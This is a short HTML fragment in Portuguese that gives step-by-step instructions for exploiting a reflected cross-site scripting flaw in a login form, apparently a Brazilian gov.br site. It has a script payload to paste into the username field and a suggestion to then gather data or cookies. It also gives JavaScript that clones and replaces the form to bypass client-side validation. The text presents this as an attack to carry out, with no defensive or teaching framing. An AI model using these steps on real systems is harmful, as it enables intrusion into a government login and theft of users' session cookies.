<section>
    <h2>Exploração do XSS no login</h2>
    <p>Use qualquer nome que não exista para ver a mensagem refletida e execute o payload abaixo colando diretamente no campo de usuário.</p>
    <pre>&lt;script&gt;alert('govbr invadido')&lt;/script&gt;</pre>
    <p>Ao autenticar com sucesso, retorne e aplique coletas ou cookies conforme necessário.</p>
    <hr />
    <p>Para desativar a validação do formulário, pode ser utilizado:</p>
    <pre>
        let formAntigo = document.querySelector("form");
        
        let formNovo = formAntigo.cloneNode(true);

        formAntigo.parentNode.replaceChild(formNovo, formAntigo);
    </pre>
</section>